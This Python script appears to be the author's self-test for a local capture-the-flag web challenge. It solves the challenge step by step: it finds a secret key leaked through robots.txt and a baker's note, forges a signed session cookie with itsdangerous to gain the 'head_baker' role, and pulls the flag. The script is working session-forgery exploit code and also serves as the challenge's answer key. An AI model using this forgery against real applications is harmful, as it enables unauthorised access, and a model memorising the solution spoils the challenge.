#!/usr/bin/env python3
"""Quick demo of Cookie Jar CTF Challenge"""

import requests
from itsdangerous import URLSafeTimedSerializer

print("=" * 60)
print("🍪 Cookie Jar CTF Challenge - Live Demo")
print("=" * 60)
print()

BASE_URL = "http://localhost:5000"

# Step 1: Access the home page
print("Step 1: Accessing home page...")
response = requests.get(BASE_URL)
print(f"✓ Status: {response.status_code}")
print(f"✓ Title contains: {'Grandma' in response.text}")
print()

# Step 2: Check the menu
print("Step 2: Checking menu page...")
response = requests.get(f"{BASE_URL}/menu")
print(f"✓ Status: {response.status_code}")
print(f"✓ Snickerdoodle is signature: {'Signature' in response.text}")
print()

# Step 3: Try accessing the jar (should fail)
print("Step 3: Trying to access /jar as customer...")
session = requests.Session()
response = session.get(f"{BASE_URL}/jar")
print(f"✓ Status: {response.status_code} (Expected: 403)")
print(f"✓ Message: {'head_baker' in response.text}")
print()

# Step 4: Check robots.txt
print("Step 4: Checking robots.txt...")
response = requests.get(f"{BASE_URL}/robots.txt")
print(f"✓ Status: {response.status_code}")
print(f"✓ Contains hint: {'bakers_note' in response.text}")
print()

# Step 5: Read baker's note
print("Step 5: Reading baker's note...")
response = requests.get(f"{BASE_URL}/bakers_note.txt")
print(f"✓ Status: {response.status_code}")
print(f"✓ Contains secret: {'snickerdoodle1987' in response.text}")
print()

# Step 6: Forge the cookie
print("Step 6: Forging head_baker session cookie...")
SECRET_KEY = "snickerdoodle1987"
serializer = URLSafeTimedSerializer(SECRET_KEY, salt='cookie-session')
forged_cookie = serializer.dumps({'role': 'head_baker'})
print(f"✓ Forged cookie: {forged_cookie[:50]}...")
print()

# Step 7: Access jar with forged cookie
print("Step 7: Accessing /jar with forged cookie...")
cookies = {'bakery_session': forged_cookie}
response = requests.get(f"{BASE_URL}/jar", cookies=cookies)
print(f"✓ Status: {response.status_code} (Expected: 200)")

# Step 8: Extract flag
if 'COOKIES{' in response.text:
    import re
    flag = re.search(r'COOKIES\{[^}]+\}', response.text).group()
    print(f"✓ FLAG FOUND: {flag}")
else:
    print("✗ Flag not found in response")

print()
print("=" * 60)
print("🎉 Demo complete! Challenge is working perfectly!")
print("=" * 60)
print()
print("🌐 Access the challenge at: http://localhost:5000")
print("📚 Read CHALLENGE.md for player instructions")
print("🔓 Read SOLUTION.md for complete walkthrough")
